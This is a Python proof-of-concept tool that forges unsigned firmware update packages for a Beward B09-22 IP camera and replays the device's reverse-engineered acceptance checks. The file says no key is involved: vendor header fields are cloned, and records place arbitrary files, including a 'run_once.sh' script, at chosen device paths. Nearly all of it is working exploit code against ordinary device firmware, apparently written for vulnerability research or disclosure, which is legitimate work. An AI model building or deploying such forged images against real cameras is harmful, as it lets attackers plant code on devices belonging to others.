#!/usr/bin/env python3
"""Forge a Beward .udx firmware package for B09-22 (DS07P-LP 3.1.0.0.4.27) and replay the device-side
checks of ix3000!SS_NETMAIN_UpdateFile (VA 0x69308) on it.

    0x00  u32 magic 0x12345678     0x10  u32 record count        0x3c  u32 magic 0x12345678
    0x04  u32 0x10                 0x14  u32 total file length
    0x08  u32 1                    0x18  u32 0x00010001           (compatibility fields)
    0x0c  u32 0x20000 (platform)   0x1a  u8 1, 0x1b u8 1, 0x1f u8 1
    0x40  records of 256 bytes: path[128] u32 size u32 offset u32 mode(8) pad[116]
    ...   record data, back to back
    -64   trailer: u32 magic, u32 0x10, 0x38 pad, u32 1, u32 (never checked), u32 magic

No key, secret or vendor tool is involved: the "compatibility fields" are copied from the vendor
package, everything else is plain arithmetic.

Usage:
  python3 forge_udx.py build --like <vendor .udx> --out poc.udx --record '<path>=<file>' [--record ...]
                              [--declared-len N]          (negative control: wrong hdr[0x14])
                              [--flip-magic]              (negative control: wrong hdr[0x00])
  python3 forge_udx.py check file.udx ...                  # replay of the device-side checks
  python3 forge_udx.py dump  file.udx ...                  # header + records
"""
import argparse
import hashlib
import pathlib
import struct

MAGIC = 0x12345678
HDR_LEN, REC_LEN, TRAILER_LEN = 64, 256, 64


def parse(data):
    hdr = struct.unpack_from('<16I', data)
    recs = []
    for i in range(hdr[4]):
        name, size, off, mode = struct.unpack_from('<128sIII', data, HDR_LEN + REC_LEN * i)
        recs.append((name.split(b'\0', 1)[0].decode('ascii', 'replace'), size, off, mode))
    trailer = struct.unpack_from('<16I', data, len(data) - TRAILER_LEN)
    return hdr, recs, trailer


def pack(records, like, declared_len=None, flip_magic=False):
    """records: list of (path, bytes).  Header and trailer are those of the vendor package <like>."""
    vhdr, _, vtrailer = parse(pathlib.Path(like).read_bytes())
    table_len = HDR_LEN + REC_LEN * len(records)
    body = b''.join(d for _p, d in records)
    total = table_len + len(body) + TRAILER_LEN
    words = list(vhdr)
    words[4], words[5] = len(records), total
    if declared_len is not None:
        words[5] = declared_len
    if flip_magic:
        words[0] = 0x12345679
    hdr = struct.pack('<16I', *words)
    table, offset = b'', table_len
    for path, data in records:
        name = path.encode('ascii')
        assert 0 < len(name) < 128 and b'\0' not in name, path       # absolute device path, or "run_once.sh"
        table += struct.pack('<128sIII116x', name, len(data), offset, 8)
        offset += len(data)
    image = hdr + table + body + struct.pack('<16I', *vtrailer)
    assert len(image) == total
    return image


def device_checks(data):
    """Mirror of ix3000 0x694ac..0x695b4 (type 0x10 = .udx). Returns (accepted, [(check, ok)])."""
    hdr, _recs, trailer = parse(data)
    rows = [
        ('len > 0x80', len(data) > 0x80),
        ('hdr[0x00] == 0x12345678', hdr[0] == MAGIC),
        ('hdr[0x3c] == 0x12345678', hdr[15] == hdr[0]),
        ('trailer[0x00] == 0x12345678', trailer[0] == hdr[0]),
        ('trailer[0x3c] == 0x12345678', trailer[15] == trailer[0]),
        ('hdr[0x10] (record count) != 0', hdr[4] != 0),
        ('received length == hdr[0x14]', len(data) == hdr[5]),
    ]
    return all(ok for _n, ok in rows), rows


def cmd_build(a):
    records = [(p.split('=', 1)[0], pathlib.Path(p.split('=', 1)[1]).read_bytes()) for p in a.record]
    image = pack(records, a.like, a.declared_len, a.flip_magic)
    pathlib.Path(a.out).write_bytes(image)
    ok, _rows = device_checks(image)
    print('built %s: %d bytes, %d record(s), sha256 %s, device checks: %s'
          % (a.out, len(image), len(records), hashlib.sha256(image).hexdigest(), 'ACCEPT' if ok else 'REJECT'))
    for p, d in records:
        print('   record %-32s %5d bytes  sha256 %s' % (p, len(d), hashlib.sha256(d).hexdigest()))


def cmd_check(a):
    rc = 0
    for f in a.file:
        data = pathlib.Path(f).read_bytes()
        ok, rows = device_checks(data)
        print('== %s (%d bytes, sha256 %s) -> %s' % (f, len(data), hashlib.sha256(data).hexdigest(), 'ACCEPT' if ok else 'REJECT'))
        for name, passed in rows:
            print('   [%s] %s' % ('ok' if passed else 'XX', name))
        rc |= 0 if ok else 1
    return rc


def cmd_dump(a):
    for f in a.file:
        data = pathlib.Path(f).read_bytes()
        hdr, recs, trailer = parse(data)
        print('== %s (%d bytes) sha256 %s' % (f, len(data), hashlib.sha256(data).hexdigest()))
        print('   header : ' + ' '.join('%08x' % w for w in hdr[:8]))
        print('           ' + ' '.join('%08x' % w for w in hdr[8:]))
        print('   trailer: ' + ' '.join('%08x' % w for w in trailer))
        for i, (name, size, off, mode) in enumerate(recs):
            print('   [%2d] off=%8d size=%8d mode=%#x %s' % (i, off, size, mode, name))


def main():
    ap = argparse.ArgumentParser()
    sub = ap.add_subparsers(dest='cmd', required=True)
    b = sub.add_parser('build')
    b.add_argument('--like', required=True, help='vendor .udx whose header/trailer fields are cloned')
    b.add_argument('--out', required=True)
    b.add_argument('--record', action='append', required=True, help="'<path on the device>=<host file>'")
    b.add_argument('--declared-len', type=int)
    b.add_argument('--flip-magic', action='store_true')
    b.set_defaults(fn=cmd_build)
    for name, fn in (('check', cmd_check), ('dump', cmd_dump)):
        p = sub.add_parser(name)
        p.add_argument('file', nargs='+')
        p.set_defaults(fn=fn)
    a = ap.parse_args()
    sys_rc = a.fn(a)
    raise SystemExit(sys_rc or 0)


if __name__ == '__main__':
    main()
